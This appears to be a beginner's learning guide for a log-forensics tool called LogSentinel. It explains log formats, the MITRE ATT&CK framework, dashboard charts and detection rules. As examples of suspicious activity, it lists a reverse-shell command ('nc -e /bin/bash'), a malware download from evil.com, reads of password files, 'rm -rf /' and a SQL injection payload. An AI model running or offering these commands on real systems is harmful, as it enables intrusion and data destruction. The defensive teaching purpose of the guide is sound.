# LogSentinel (VellumIR) - Complete Learning Guide
## From Zero to Hero: Understanding Digital Forensics & Incident Response

---

## Table of Contents
1. [What is Digital Forensics?](#what-is-digital-forensics)
2. [Understanding Security Logs](#understanding-security-logs)
3. [How LogSentinel Works: The Complete Journey](#how-logsentinel-works)
4. [Understanding MITRE ATT&CK Framework](#understanding-mitre-attck)
5. [The 13 Dashboard Charts Explained](#dashboard-charts-explained)
6. [Detection Rules: How We Catch Attackers](#detection-rules-explained)
7. [Attack Chains: Connecting the Dots](#attack-chains)
8. [Hands-On Walkthrough](#hands-on-walkthrough)
9. [Real-World Attack Scenarios](#real-world-scenarios)

---

## 1. What is Digital Forensics?

### The Crime Scene Analogy

Imagine a burglar breaks into a house. Detectives arrive and look for:
- **Fingerprints** (who was here?)
- **Footprints** (where did they go?)
- **Broken windows** (how did they get in?)
- **Missing items** (what did they take?)
- **Timeline** (when did this happen?)

**Digital Forensics is the same, but for computers!**

When a hacker attacks a computer system, they leave "digital footprints" called **logs**. LogSentinel is like a detective that:
1. Collects all the evidence (log files)
2. Analyzes the footprints (parses logs)
3. Identifies the criminal (detects attacks)
4. Reconstructs the crime (correlates events)
5. Writes a report (generates findings)

### Why Do We Need This?

**Real-World Problem**:
- A company has 100 servers generating 1 million log entries per day
- A hacker spent 3 weeks inside the network
- Security team has to find the attack manually = 200+ hours of work
- **LogSentinel does this in 5 minutes!**



---

## 2. Understanding Security Logs

### What is a Log?

A **log** is like a diary that computers keep. Every action gets written down:

```
[2026-01-15 03:14:22] User "john" logged in from IP 192.168.1.5
[2026-01-15 03:15:10] User "john" opened file "passwords.txt"
[2026-01-15 03:16:45] User "john" logged out
```

### Types of Logs (The 7 Formats We Support)

#### 1. **Web Server Logs (Apache/Nginx)**
**What it records**: Every website visit

**Example**:
```
192.168.1.5 - - [15/Jan/2026:03:14:22] "GET /admin HTTP/1.1" 404 512
```

**Translation**:
- `192.168.1.5` = Visitor's IP address (like their home address)
- `GET /admin` = They tried to access the admin page
- `404` = Page not found (they were looking for something that doesn't exist)

**Why it matters**: If someone tries `/admin` 100 times, they're probably a hacker trying to break in!

#### 2. **Authentication Logs (Linux Auth)**
**What it records**: Login attempts (successful and failed)

**Example**:
```
Jan 15 03:14:22 webserver sshd[1337]: Failed password for admin from 192.168.1.5
```

**Translation**:
- Someone from IP `192.168.1.5` tried to login as "admin"
- They used the wrong password
- The login failed

**Why it matters**: 10 failed logins in 1 minute = brute force attack (hacker guessing passwords)!

#### 3. **Firewall Logs**
**What it records**: Network traffic (who's trying to connect to what)

**Example**:
```
Jan 15 03:14:22 firewall kernel: iptables-DROP: SRC=192.168.1.5 DST=10.0.0.1 PROTO=TCP DPT=22
```

**Translation**:
- Source IP `192.168.1.5` tried to connect to `10.0.0.1`
- They wanted to use port 22 (SSH - remote login)
- Firewall DROPPED (blocked) the connection

**Why it matters**: If someone tries 1000 different ports, they're scanning for vulnerabilities!

#### 4. **DNS Logs**
**What it records**: Website lookups (like using a phone book)

**Example**:
```
15-Jan-2026 03:14:22 queries: client 192.168.1.5: query: xjk3h9f2m8q1p7r4.com IN A
```

**Translation**:
- IP `192.168.1.5` asked "What's the address of xjk3h9f2m8q1p7r4.com?"
- That domain name looks random (not like google.com or facebook.com)

**Why it matters**: Random domain names = malware calling home to hacker's server!

#### 5. **Docker Logs**
**What it records**: Container application messages

**Example**:
```json
{"log":"Authentication failed for user admin\n","stream":"stderr","time":"2026-01-15T03:14:22Z"}
```

**Translation**:
- A Docker container (like a mini-computer inside your computer)
- Reported an authentication failure
- Someone tried to login and failed

**Why it matters**: Tracks what's happening inside containerized applications!

#### 6. **Cloud Logs (AWS/Azure/GCP)**
**What it records**: Cloud service actions

**Example**:
```json
{"eventName":"ConsoleLogin","userIdentity":{"userName":"admin"},"sourceIPAddress":"192.168.1.5","errorCode":"Failed"}
```

**Translation**:
- User "admin" tried to login to AWS console
- They came from IP `192.168.1.5`
- Login failed

**Why it matters**: Cloud accounts control your entire infrastructure - must monitor closely!

#### 7. **Windows Event Logs (EVTX)**
**What it records**: Windows system events

**Example**:
```
Event ID 4625: Failed logon
User: admin
Source IP: 192.168.1.5
```

**Translation**:
- Windows recorded a failed login attempt
- Event ID 4625 is the code for "failed logon"
- User "admin" from IP `192.168.1.5` failed to login

**Why it matters**: Windows Event IDs tell us exactly what happened!



---

## 3. How LogSentinel Works: The Complete Journey

### Step-by-Step: What Happens When You Upload a Log File

```
YOU → Upload logs → LogSentinel → Magic happens → Beautiful dashboard + Report
```

Let's break down the "magic" into simple steps:

### **STEP 1: File Upload** 📁
**What happens**: You drag and drop log files into the web interface

**Behind the scenes**:
- Files saved to `tmp/` folder with unique job ID
- System creates a background task to process them
- You get a job ID to track progress

**Code location**: `app.py` → `api_upload_logs()`

**Real-world analogy**: Like dropping off evidence bags at the police lab

---

### **STEP 2: Format Detection** 🔍
**What happens**: Tool figures out what type of log it is

**Behind the scenes** (`core/detector.py`):
1. Reads first 10 lines of the file
2. Checks file extension (`.evtx`, `.json`, `.log`)
3. Looks for patterns in the text:
   - See "sshd" or "Failed password" → It's an auth log!
   - See IP addresses + HTTP methods → It's a web log!
   - See "DROP" or "ACCEPT" → It's a firewall log!
4. Gives a confidence score (0.0 to 1.0)

**Example**:
```python
# File contains: "Failed password for admin from 192.168.1.5"
# Detector thinks: "I see 'Failed password' and 'from [IP]'"
# Conclusion: "This is an auth log with 90% confidence!"
```

**Real-world analogy**: Like a detective identifying if evidence is a fingerprint, DNA, or footprint

---

### **STEP 3: Parsing (Extracting Information)** 📝
**What happens**: Tool reads each line and extracts important information

**Behind the scenes** (`parsers/*.py`):
Uses **regex patterns** (like search formulas) to find:
- IP addresses
- Usernames
- Timestamps
- Actions performed

**Example with Apache log**:
```
Input line:
192.168.1.5 - - [15/Jan/2026:03:14:22] "GET /admin HTTP/1.1" 404 512

Regex pattern extracts:
- src_ip: 192.168.1.5
- timestamp: 15/Jan/2026:03:14:22
- method: GET
- url: /admin
- status: 404
```

**Real-world analogy**: Like reading a witness statement and highlighting key facts

---

### **STEP 4: Normalization (Making Everything Uniform)** 🔄
**What happens**: Converts all different log formats into ONE standard format

**Behind the scenes** (`core/normalizer.py`):
No matter what log type, we create the same structure:

```python
{
    'timestamp': '2026-01-15T03:14:22+00:00',  # Always UTC time
    'src_ip': '192.168.1.5',                   # Source IP
    'dst_ip': '10.0.0.1',                      # Destination IP
    'user': 'admin',                           # Username
    'hostname': 'webserver',                   # Computer name
    'event_type': 'ssh_failed_login',          # What happened
    'severity': 'MEDIUM',                      # How serious
    'raw_line': 'original log line...',        # Original text
    'source_file': 'auth.log',                 # Which file
    'log_format': 'auth_log'                   # Log type
}
```

**Why this matters**: Now we can compare events from Apache, Windows, and Firewall logs together!

**Real-world analogy**: Like translating witness statements from different languages into English

---

### **STEP 5: Storage (Saving to Database)** 💾
**What happens**: All events saved to SQLite database

**Behind the scenes** (`core/storage.py`):
- Creates tables: `events`, `alerts`, `sessions`, `iocs`
- Inserts all parsed events
- Calculates SHA-256 hash of original file (for evidence integrity)
- Creates indexes for fast searching

**Database structure**:
```
cases table: Stores investigation info (case name, analyst, date)
    ↓
events table: Stores all log entries (1 million+ rows)
    ↓
alerts table: Stores detected threats
    ↓
sessions table: Stores correlated attack chains
```

**Real-world analogy**: Like filing evidence in organized cabinets with labels

---

### **STEP 6: Enrichment (Adding Extra Information)** 🌍
**What happens**: Tool looks up additional information about IP addresses

**Behind the scenes** (`intel/enrichment.py`):
1. Extracts all unique IP addresses from events
2. Queries ip-api.com: "Where is 192.168.1.5 located?"
3. Gets back: Country, City, ISP, Latitude, Longitude
4. Caches results (so we don't ask twice for same IP)

**Example**:
```
IP: 192.168.1.5
Query result:
- Country: Russia
- City: Moscow
- ISP: Suspicious Hosting Ltd
- Lat/Lon: 55.7558, 37.6173
```

**Why this matters**: If 100 attacks come from Russia but your company is in USA, that's suspicious!

**Real-world analogy**: Like looking up a suspect's address in a database

---

### **STEP 7: Detection Rules (Finding Attacks)** 🚨
**What happens**: Tool runs 22 detection rules to find malicious activity

**Behind the scenes** (`core/rules.py`):
Each rule is like a detective looking for a specific crime pattern.

**Example - Brute Force Detection**:
```python
Rule: "If same IP has 5+ failed logins in 60 seconds → ALERT!"

How it works:
1. Filter events to only failed logins
2. Group by source IP
3. For each IP, check if 5+ failures happened within 60 seconds
4. If yes → Create CRITICAL alert
```

**All 22 rules explained later in this guide!**

**Real-world analogy**: Like having 22 detectives, each specialized in one type of crime

---

### **STEP 8: Correlation (Connecting Events)** 🔗
**What happens**: Tool groups related events into "attack sessions"

**Behind the scenes** (`core/correlator.py`):
1. Groups events by source IP
2. Uses 30-minute sliding window (events within 30 min = same session)
3. Maps events to attack stages:
   - Reconnaissance (scanning, probing)
   - Initial Access (first successful entry)
   - Privilege Escalation (getting admin rights)
   - Lateral Movement (spreading to other systems)
4. If attacker crosses 3+ stages → CRITICAL alert!

**Example**:
```
Attacker 192.168.1.5:
03:00 - Scanned 100 ports (Reconnaissance)
03:15 - Failed login 10 times (Initial Access attempt)
03:20 - Successful login! (Initial Access)
03:25 - Ran "sudo -i" command (Privilege Escalation)
03:30 - Accessed other servers (Lateral Movement)

Result: CRITICAL - Multi-stage attack detected!
```

**Real-world analogy**: Like connecting multiple crimes to the same criminal

---

### **STEP 9: Visualization (Creating Charts)** 📊
**What happens**: Tool creates 13 interactive charts showing findings

**Behind the scenes** (`web/static/dashboard.js`):
- Fetches data from database via API calls
- Uses Chart.js library to draw charts
- Updates in real-time as you filter by time range

**Charts created** (explained in detail later):
1. Timeline - When did attacks happen?
2. Top IPs - Who attacked most?
3. Severity - How serious are the threats?
4. And 10 more...

**Real-world analogy**: Like creating a crime board with photos, timelines, and connections

---

### **STEP 10: Report Generation** 📄
**What happens**: Tool creates professional HTML and PDF reports

**Behind the scenes** (`reports/*.py`):
1. **Executive Summary**: Auto-generates prose description
2. **Evidence Inventory**: Lists all files with SHA-256 hashes
3. **Priority Alerts**: Top 10 most critical findings
4. **Attack Chains**: Visual representation of multi-stage attacks
5. **IOCs**: List of malicious IPs, domains, hashes
6. **Recommendations**: Suggested actions to fix issues

**Real-world analogy**: Like writing the final police report for court



---

## 4. Understanding MITRE ATT&CK Framework

### What is MITRE ATT&CK?

**Simple explanation**: It's like a "Criminal Playbook" for hackers.

Imagine the FBI created a book listing every technique criminals use:
- Chapter 1: How to break into houses
- Chapter 2: How to steal cars
- Chapter 3: How to cover your tracks

**MITRE ATT&CK is the same for cyber attacks!**

### The ATT&CK Matrix

MITRE organized hacker techniques into **14 stages** (called Tactics):

```
1. Reconnaissance → Gathering information
2. Resource Development → Preparing tools
3. Initial Access → Getting in
4. Execution → Running malicious code
5. Persistence → Staying hidden
6. Privilege Escalation → Getting admin rights
7. Defense Evasion → Avoiding detection
8. Credential Access → Stealing passwords
9. Discovery → Exploring the network
10. Lateral Movement → Spreading to other systems
11. Collection → Gathering data
12. Command and Control → Communicating with hacker
13. Exfiltration → Stealing data out
14. Impact → Causing damage
```

### Technique IDs

Each technique has a unique ID like **T1110** (Brute Force)

**Example techniques we detect**:
- **T1110** - Brute Force (guessing passwords)
- **T1078** - Valid Accounts (using stolen credentials)
- **T1190** - Exploit Public-Facing Application (SQL injection)
- **T1548** - Abuse Elevation Control Mechanism (privilege escalation)
- **T1070.001** - Clear Windows Event Logs (covering tracks)

### Why This Matters

When LogSentinel detects an attack, it tells you:
1. **What happened**: "Brute force attack detected"
2. **MITRE technique**: "T1110 - Brute Force"
3. **What to do**: Look up T1110 on MITRE website for:
   - How the attack works
   - How to detect it
   - How to prevent it
   - Real-world examples

**Real-world analogy**: Like a detective saying "This is a Category 3 burglary according to the FBI manual"

### How We Use MITRE in LogSentinel

Every detection rule maps to a MITRE technique:

```python
Alert: {
    'rule_name': 'brute_force_ssh',
    'mitre_technique': 'T1110',  ← This!
    'description': '10 failed logins from 192.168.1.5',
    'severity': 'CRITICAL'
}
```

**Benefits**:
1. **Standardization**: Everyone speaks the same language
2. **Learning**: New analysts can look up techniques
3. **Reporting**: Management understands "T1110" means brute force
4. **Comparison**: Compare your attacks to industry trends



---

## 5. The 13 Dashboard Charts Explained

### Chart 1: Event Timeline (Line Chart) 📈

**What it shows**: Number of events over time

**Educational purpose**: Identify when attacks happened

**How to read it**:
- X-axis (horizontal): Time (hours, days)
- Y-axis (vertical): Number of events
- **Spike = Something happened!**

**Example interpretation**:
```
Normal day: 100-200 events per hour (flat line)
Attack day: Suddenly 5000 events at 3 AM (huge spike!)
```

**What the spike means**:
- Brute force attack (thousands of login attempts)
- Port scan (attacker testing many ports)
- DDoS attack (flooding with traffic)

**Technical details**:
- Data source: `get_timeline_data()` in `extended_metrics.py`
- Granularity options: 15min, 30min, 1hour, 6hours, 12hours
- SQL query groups events by time buckets

**Real-world analogy**: Like a heart rate monitor - flat is normal, spikes mean trouble

---

### Chart 2: Top Source IPs (Horizontal Bar Chart) 📊

**What it shows**: Which IP addresses generated the most events

**Educational purpose**: Identify the attackers

**How to read it**:
- Each bar = one IP address
- Longer bar = more events from that IP
- **Top IP is usually the attacker!**

**Example interpretation**:
```
192.168.1.5: ████████████████████ 5000 events ← Attacker!
192.168.1.10: ███ 150 events ← Normal user
192.168.1.15: ██ 80 events ← Normal user
```

**What it means**:
- If one IP has 10x more events than others → Suspicious!
- If IP is from foreign country → Investigate!
- If IP changes frequently → Attacker using VPN/proxy

**Technical details**:
- Data source: `get_dashboard_data()['top_ips']`
- SQL: `SELECT src_ip, COUNT(*) FROM events GROUP BY src_ip ORDER BY count DESC LIMIT 20`
- Shows top 20 IPs

**Real-world analogy**: Like a "Most Wanted" poster showing the top criminals

---

### Chart 3: Severity Distribution (Doughnut Chart) 🍩

**What it shows**: Breakdown of event severity levels

**Educational purpose**: Understand how serious the threats are

**Severity levels explained**:
- **CRITICAL** (Red): Immediate action required! (successful attacks, data theft)
- **HIGH** (Orange): Very serious (attack attempts, vulnerabilities)
- **MEDIUM** (Yellow): Concerning (suspicious activity, policy violations)
- **LOW** (Blue): Minor issues (failed attempts, warnings)
- **INFO** (Gray): Normal activity (successful logins, routine operations)

**How to read it**:
- Each slice = one severity level
- Bigger slice = more events of that severity
- **Big red slice = Bad news!**

**Example interpretation**:
```
CRITICAL: 5% (50 events) ← Need to investigate NOW!
HIGH: 15% (150 events) ← Review today
MEDIUM: 30% (300 events) ← Review this week
LOW: 20% (200 events) ← Review when time permits
INFO: 30% (300 events) ← Normal, ignore
```

**What it means**:
- Mostly INFO/LOW = Healthy system
- Lots of CRITICAL/HIGH = Under attack or misconfigured

**Technical details**:
- Data source: `get_dashboard_data()['severity']`
- SQL: `SELECT severity, COUNT(*) FROM events GROUP BY severity`
- Colors: CRITICAL=#d50000, HIGH=#ff5252, MEDIUM=#ffd600, LOW=#2196f3, INFO=#666

**Real-world analogy**: Like a hospital triage - red tags are critical, green tags can wait

---

### Chart 4: Log Source Distribution (Bar Chart) 📁

**What it shows**: How many events came from each log type

**Educational purpose**: Understand your data sources

**How to read it**:
- Each bar = one log format (apache, auth_log, firewall, etc.)
- Height = number of events from that source

**Example interpretation**:
```
apache: ████████ 8000 events ← Web server very active
auth_log: ████ 4000 events ← Many login attempts
firewall: ██ 2000 events ← Some blocked traffic
dns_log: █ 1000 events ← Normal DNS queries
```

**What it means**:
- Unbalanced distribution might indicate:
  - One system under heavy attack
  - Missing logs from other systems
  - Configuration issues

**Technical details**:
- Data source: `get_dashboard_data()['sources']`
- SQL: `SELECT log_format, COUNT(*) FROM events GROUP BY log_format`
- Supported formats: apache, auth_log, firewall, dns_log, docker_log, cloud_json, evtx

**Real-world analogy**: Like counting how many witnesses came from each location

---

### Chart 5: Top Targeted Users (Horizontal Bar Chart) 👤

**What it shows**: Which user accounts were targeted most

**Educational purpose**: Identify compromised or targeted accounts

**How to read it**:
- Each bar = one username
- Longer bar = more events involving that user

**Example interpretation**:
```
admin: ████████████ 1200 events ← Heavily targeted!
root: ████████ 800 events ← Also targeted
john: ███ 300 events ← Normal user activity
```

**What it means**:
- "admin", "root", "administrator" always targeted (default accounts)
- If your CEO's username appears → Targeted attack!
- Many events for one user → Either compromised or under attack

**Technical details**:
- Data source: `get_extended_metrics()['top_users']`
- SQL: `SELECT user, COUNT(*) FROM events WHERE user IS NOT NULL GROUP BY user ORDER BY count DESC LIMIT 10`
- Filters out NULL and empty usernames

**Real-world analogy**: Like identifying which person in a building was followed most by suspicious individuals

---

### Chart 6: Top Attacked Systems (Horizontal Bar Chart) 🖥️

**What it shows**: Which servers/computers were targeted most

**Educational purpose**: Identify vulnerable or compromised systems

**How to read it**:
- Each bar = one hostname (computer name)
- Longer bar = more events on that system

**Example interpretation**:
```
webserver: ████████████ 1500 events ← Under attack!
database: ████ 400 events ← Some activity
fileserver: ██ 200 events ← Normal
```

**What it means**:
- Public-facing servers (web, email) usually have more events
- Internal servers with high activity → Lateral movement?
- One system with 10x more events → Investigate!

**Technical details**:
- Data source: `get_extended_metrics()['top_hostnames']`
- SQL: `SELECT hostname, COUNT(*) FROM events WHERE hostname IS NOT NULL GROUP BY hostname ORDER BY count DESC LIMIT 10`

**Real-world analogy**: Like identifying which buildings in a city had the most break-in attempts

---

### Chart 7: Failed vs Successful Logins (Doughnut Chart) 🔐

**What it shows**: Ratio of failed to successful login attempts

**Educational purpose**: Measure brute force effectiveness

**How to read it**:
- Red slice = Failed logins
- Green slice = Successful logins
- **Big red slice = Brute force attack!**

**Example interpretation**:
```
Scenario 1 (Normal):
Failed: 10% (10 attempts)
Successful: 90% (90 attempts)
→ Users occasionally mistype passwords

Scenario 2 (Attack):
Failed: 95% (950 attempts)
Successful: 5% (50 attempts)
→ Brute force attack! Investigate successful logins!
```

**What it means**:
- High failure rate (>80%) = Brute force attack
- If attack succeeded (some green) = Compromised account!
- Normal systems: 5-10% failure rate

**Technical details**:
- Data source: `get_extended_metrics()['login_ratio']`
- SQL counts events with types: `ssh_failed_login`, `ssh_successful_login`, `docker_auth_failure`, `cloud_login_failure`, etc.
- Calculates ratio: `(successful / failed) * 100`

**Real-world analogy**: Like tracking how many times someone tried a door before getting in

---

### Chart 8: MITRE ATT&CK Techniques (Horizontal Bar Chart) 🎯

**What it shows**: Which attack techniques were detected

**Educational purpose**: Understand attacker tactics

**How to read it**:
- Each bar = one MITRE technique (T1110, T1078, etc.)
- Longer bar = more detections of that technique

**Example interpretation**:
```
T1110 (Brute Force): ████████ 8 detections ← Main attack method
T1078 (Valid Accounts): ████ 4 detections ← Some succeeded
T1548 (Privilege Escalation): ██ 2 detections ← Attacker got admin!
```

**What it means**:
- Shows attacker's playbook
- Multiple techniques = Sophisticated attacker
- Progression (T1110 → T1078 → T1548) = Successful attack chain

**Common techniques**:
- **T1110**: Brute Force - Guessing passwords
- **T1078**: Valid Accounts - Using stolen credentials
- **T1190**: Exploit Public-Facing Application - SQL injection, XSS
- **T1595**: Active Scanning - Port scans, directory enumeration
- **T1548**: Abuse Elevation Control - Privilege escalation
- **T1070.001**: Clear Windows Event Logs - Covering tracks

**Technical details**:
- Data source: `get_extended_metrics()['mitre_techniques']`
- SQL: `SELECT mitre_technique, COUNT(*) FROM alerts WHERE mitre_technique IS NOT NULL GROUP BY mitre_technique`
- Links to MITRE website for each technique

**Real-world analogy**: Like categorizing crimes (burglary, theft, vandalism) by FBI classification

---

### Chart 9: Geographic Heatmap (Bubble Chart) 🌍

**What it shows**: Where attackers are located geographically

**Educational purpose**: Identify attack origins

**How to read it**:
- Each bubble = one country
- X-axis = Longitude (east-west position)
- Y-axis = Latitude (north-south position)
- Bubble size = number of attacks from that location
- **Bigger bubble = More attacks!**

**Example interpretation**:
```
Large bubble in Russia (55.7°N, 37.6°E): 500 attacks
Medium bubble in China (39.9°N, 116.4°E): 200 attacks
Small bubble in USA (37.7°N, -122.4°W): 50 attacks
```

**What it means**:
- Attacks from foreign countries → External threat
- Attacks from your country → Could be insider or local attacker
- Concentrated in one location → Targeted attack
- Spread globally → Botnet or distributed attack

**How geolocation works**:
1. Extract IP address (e.g., 192.168.1.5)
2. Query ip-api.com: "Where is this IP?"
3. Get response: Country, City, ISP, Lat/Lon
4. Cache result (don't query same IP twice)
5. Plot on map

**Technical details**:
- Data source: `get_extended_metrics()['geo_heatmap']`
- SQL: `SELECT g.country, g.lat, g.lon, COUNT(*) FROM events e JOIN geo_cache g ON e.src_ip = g.ip GROUP BY g.country`
- API: ip-api.com (free, 45 requests/minute)
- Cache table: `geo_cache` stores IP → Location mapping

**Real-world analogy**: Like a crime map showing where criminals are based

---

### Chart 10: Top Commands Executed (Horizontal Bar Chart) ⌨️

**What it shows**: Most frequently executed commands

**Educational purpose**: Identify malicious commands

**How to read it**:
- Each bar = one command
- Longer bar = command executed more times

**Example interpretation**:
```
sudo -i: ████████ 8 times ← Privilege escalation!
cat /etc/passwd: ████ 4 times ← Reading password file!
rm -rf /: ██ 2 times ← Destructive command!
ls: █ 1 time ← Normal command
```

**Suspicious commands**:
- `sudo -i`, `su root` → Becoming admin
- `cat /etc/passwd`, `cat /etc/shadow` → Stealing passwords
- `nc -e /bin/bash` → Reverse shell (hacker remote access)
- `rm -rf /` → Deleting everything
- `wget http://evil.com/malware.sh` → Downloading malware

**What it means**:
- Normal commands (ls, cd, pwd) → OK
- Admin commands (sudo, su) → Investigate who ran them
- Destructive commands (rm, dd) → Potential sabotage
- Network commands (nc, wget, curl) → Data exfiltration?

**Technical details**:
- Data source: `get_extended_metrics()['top_commands']`
- Extracts from: sudo logs, PowerShell logs, process creation events, Docker logs, Cloud logs
- SQL: `SELECT raw_line, COUNT(*) FROM events WHERE event_type LIKE '%sudo%' OR event_type = 'process_created' GROUP BY raw_line LIMIT 10`

**Real-world analogy**: Like reviewing security camera footage to see what actions people took

---

### Chart 11: Priority Alerts Table 🚨

**What it shows**: List of all detected threats

**Educational purpose**: See exactly what was detected

**Columns explained**:
- **Timestamp**: When the alert fired
- **Severity**: CRITICAL/HIGH/MEDIUM/LOW
- **Rule Name**: Which detection rule triggered
- **MITRE Technique**: Attack classification
- **Source IP**: Who did it
- **Description**: What happened

**Example row**:
```
| 03:14:22 | CRITICAL | brute_force_ssh | T1110 | 192.168.1.5 | 10 failed logins in 60s |
```

**How to use it**:
1. Sort by severity (CRITICAL first)
2. Click on IP to see all events from that attacker
3. Look up MITRE technique for remediation steps
4. Investigate the timeframe

**Technical details**:
- Data source: `get_alerts(case_id)`
- SQL: `SELECT * FROM alerts WHERE case_id = ? ORDER BY timestamp DESC`
- Color-coded severity badges
- Clickable rows for drill-down

**Real-world analogy**: Like a police blotter listing all crimes reported

---

### Chart 12: Attack Chain Visualization 🔗

**What it shows**: Multi-stage attacks reconstructed

**Educational purpose**: See the complete attack story

**How to read it**:
```
Attacker: 192.168.1.5 | Severity: CRITICAL
Stages: Reconnaissance → Initial Access → Valid Account → Privilege Escalation
Duration: 03:00:00 to 03:45:00 | 47 events
```

**Attack stages explained**:
1. **Reconnaissance**: Scanning, probing (port scans, 404 errors)
2. **Initial Access**: First entry attempt (brute force, SQL injection)
3. **Valid Account**: Successful login (using stolen/guessed credentials)
4. **Persistence**: Staying hidden (creating backdoors, scheduled tasks)
5. **Privilege Escalation**: Getting admin rights (sudo, exploits)
6. **Lateral Movement**: Spreading to other systems
7. **Collection**: Gathering data (file access, database queries)
8. **Exfiltration**: Stealing data out (reverse shells, uploads)

**Example interpretation**:
```
03:00 - Reconnaissance: Scanned 100 ports
03:15 - Initial Access: 10 failed SSH logins
03:20 - Valid Account: Successful SSH login!
03:25 - Privilege Escalation: Ran "sudo -i"
03:30 - Lateral Movement: Connected to database server
03:35 - Collection: Accessed customer database
03:40 - Exfiltration: Uploaded data to external server

Result: Complete attack chain! Attacker got in, became admin, and stole data!
```

**What it means**:
- 1-2 stages = Failed attack attempt
- 3-4 stages = Partially successful attack
- 5+ stages = Successful breach! Investigate immediately!

**Technical details**:
- Data source: `get_sessions(case_id)`
- Correlation engine groups events by IP within 30-minute windows
- Maps event types to kill chain stages
- Generates CRITICAL alert if 3+ stages crossed

**Real-world analogy**: Like reconstructing a heist - planning, entry, vault access, escape

---

### Chart 13: IOC List (Indicators of Compromise) 🔍

**What it shows**: Malicious artifacts found

**Educational purpose**: Identify what to block/investigate

**IOC types**:
- **IP addresses**: Attacker IPs to block
- **Domain names**: Malicious websites to block
- **File hashes**: Malware signatures
- **URLs**: Malicious links
- **Email addresses**: Phishing senders

**How to read it**:
```
• 192.168.1.5 (CRITICAL) - IP | Brute force attacker
• evil.com (HIGH) - Domain | Malware C2 server
• xjk3h9f2m8q1p7r4.com (MEDIUM) - Domain | DGA domain
```

**What to do with IOCs**:
1. **Block at firewall**: Prevent future connections
2. **Add to threat intel**: Share with security community
3. **Search other logs**: Did this IOC appear elsewhere?
4. **Report to authorities**: If serious crime

**Technical details**:
- Data source: `get_iocs(case_id)`
- Extraction: `ioc_matcher.py` scans events for known bad patterns
- SQL: `SELECT * FROM iocs WHERE case_id = ? ORDER BY severity DESC`
- Color-coded by severity

**Real-world analogy**: Like a "wanted" list of criminals and their vehicles



---

## 6. Detection Rules: How We Catch Attackers

### Understanding Detection Rules

**What is a detection rule?**
A rule is like a security guard looking for specific suspicious behavior.

**Example in plain English**:
```
IF someone tries to login AND fails 5 times in 60 seconds
THEN alert "Brute force attack!"
```

### The 22 Detection Rules Explained

---

#### Rule 1: Brute Force SSH (T1110)
**What it detects**: Password guessing attacks

**How it works**:
1. Looks for failed login events (`ssh_failed_login`, `failed_login`)
2. Groups by source IP
3. Counts failures within 60-second window
4. If 5+ failures → CRITICAL alert

**Real-world example**:
```
03:14:00 - Failed login from 192.168.1.5
03:14:10 - Failed login from 192.168.1.5
03:14:20 - Failed login from 192.168.1.5
03:14:30 - Failed login from 192.168.1.5
03:14:40 - Failed login from 192.168.1.5
→ ALERT: Brute force detected!
```

**Why 5 failures?**
- Normal users mistype password 1-2 times
- Attackers try hundreds/thousands of passwords
- 5 is the sweet spot (catches attacks, minimizes false positives)

**Code location**: `core/rules.py` → `rule_brute_force_ssh()`

---

#### Rule 2: Successful Brute Force (T1110 + T1078)
**What it detects**: Brute force that succeeded

**How it works**:
1. Checks if Rule 1 fired (brute force detected)
2. Looks for successful login from same IP within 30 minutes
3. If found → CRITICAL alert (attacker got in!)

**Real-world example**:
```
03:14:00 - Brute force alert fired for 192.168.1.5
03:20:00 - Successful login from 192.168.1.5
→ ALERT: Brute force succeeded! Account compromised!
```

**Why this matters**:
- Failed brute force = Annoying but harmless
- Successful brute force = BREACH! Immediate action required!

**Code location**: `core/rules.py` → `rule_successful_brute_force()`

---

#### Rule 3: Web Reconnaissance (T1595)
**What it detects**: Directory enumeration / scanning

**How it works**:
1. Looks for HTTP 404 errors (page not found)
2. Groups by source IP
3. Counts 404s within 5-minute window
4. If 50+ 404s → HIGH alert

**Real-world example**:
```
Attacker tries:
/admin → 404
/administrator → 404
/wp-admin → 404
/phpmyadmin → 404
... (50 more attempts)
→ ALERT: Web reconnaissance detected!
```

**Why this matters**:
- Normal users get 1-2 404s (mistyped URL)
- Attackers try hundreds of URLs looking for admin panels
- This is the first step before SQL injection or exploitation

**Code location**: `core/rules.py` → `rule_web_recon()`

---

#### Rule 4: SQL Injection Attempt (T1190)
**What it detects**: Database attack attempts

**How it works**:
1. Looks for SQL keywords in URLs:
   - `UNION SELECT`
   - `OR 1=1`
   - `DROP TABLE`
   - `' OR '1'='1`
2. If found → HIGH alert

**Real-world example**:
```
Normal request:
GET /search?q=shoes

Malicious request:
GET /search?q=shoes' UNION SELECT password FROM users--
→ ALERT: SQL injection attempt!
```

**Why this matters**:
- SQL injection can expose entire database
- Attackers can steal passwords, credit cards, personal data
- One of the most dangerous web attacks

**Code location**: `parsers/apache.py` → `_classify_request()` + `core/rules.py` → `rule_sqli_attempt()`

---

#### Rule 5: Malicious User Agent (T1595)
**What it detects**: Automated hacking tools

**How it works**:
1. Checks User-Agent header (identifies browser/tool)
2. Looks for known hacking tools:
   - `sqlmap` (SQL injection tool)
   - `nikto` (web scanner)
   - `nmap` (port scanner)
   - `masscan` (fast port scanner)
   - `Havij` (SQL injection tool)
3. If found → HIGH alert

**Real-world example**:
```
Normal browser:
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/91.0

Hacking tool:
User-Agent: sqlmap/1.5.2
→ ALERT: Malicious scanning tool detected!
```

**Why this matters**:
- Automated tools scan thousands of sites per day
- Presence of these tools = Serious attacker (not script kiddie)
- Block immediately!

**Code location**: `parsers/apache.py` → `_classify_request()` + `core/rules.py` → `rule_malicious_user_agent()`

---

#### Rule 6: Sensitive Endpoint Access (T1083)
**What it detects**: Attempts to access sensitive files/directories

**How it works**:
1. Checks if URL contains sensitive paths:
   - `/admin`
   - `/.env` (environment variables with passwords)
   - `/config`
   - `/.git` (source code repository)
   - `/wp-admin` (WordPress admin)
2. If found → MEDIUM alert

**Real-world example**:
```
Attacker tries:
GET /.env
→ ALERT: Attempted to access environment file (contains passwords!)
```

**Why this matters**:
- `.env` files contain database passwords, API keys
- `/admin` panels allow system control
- `.git` folders expose source code
- One successful access = Game over

**Code location**: `parsers/apache.py` → `_classify_request()` + `core/rules.py` → `rule_sensitive_endpoint()`

---

#### Rule 7: Time Anomaly Login (T1078)
**What it detects**: Logins at unusual hours

**How it works**:
1. Checks successful login events
2. Extracts hour from timestamp
3. If hour is between 00:00-05:00 UTC → MEDIUM alert

**Real-world example**:
```
Normal: User logs in at 09:00 (work hours)
Suspicious: User logs in at 02:00 (middle of night)
→ ALERT: Off-hours login detected!
```

**Why this matters**:
- Employees don't work at 2 AM
- Attackers often work at night (different timezone)
- Compromised accounts used outside normal hours

